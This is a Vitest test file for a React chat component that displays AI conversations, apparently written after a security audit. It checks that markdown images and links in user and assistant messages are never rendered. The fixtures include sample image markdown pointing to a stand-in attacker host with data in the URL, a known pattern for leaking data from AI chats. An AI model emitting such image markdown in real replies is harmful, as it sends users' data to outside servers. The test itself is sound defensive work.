/**
 * MessageList never renders an image: a markdown image in a message would
 * make the browser call a third-party server (tracking pixel, data leaving
 * through the URL). Audit of 14 December 2026, lot 3.
 */
import { describe, expect, it } from 'vitest';
import { render, screen } from '@testing-library/react';

import { MessageList } from '@/app/components/ai/parts/MessageList';

describe('MessageList — no remote content', () => {
  it('drops markdown images from both roles and keeps the text', () => {
    const { container } = render(
      <MessageList
        isStreaming={false}
        messages={[
          {
            role: 'user',
            content:
              '<user_question>\navant ![pixel](https://evil.example/p.png?d=secret) après\n</user_question>',
          },
          { role: 'assistant', content: 'réponse ![x](https://evil.example/q.png) finale' },
        ]}
      />,
    );
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('evil.example');
    expect(screen.getByText(/réponse/)).toBeInTheDocument();
    expect(screen.getByText(/avant/)).toBeInTheDocument();
  });

  it('renders links as plain underlined text, never as anchors', () => {
    const { container } = render(
      <MessageList
        isStreaming={false}
        messages={[{ role: 'assistant', content: 'voir [ici](https://evil.example/) merci' }]}
      />,
    );
    expect(container.querySelector('a')).toBeNull();
  });
});
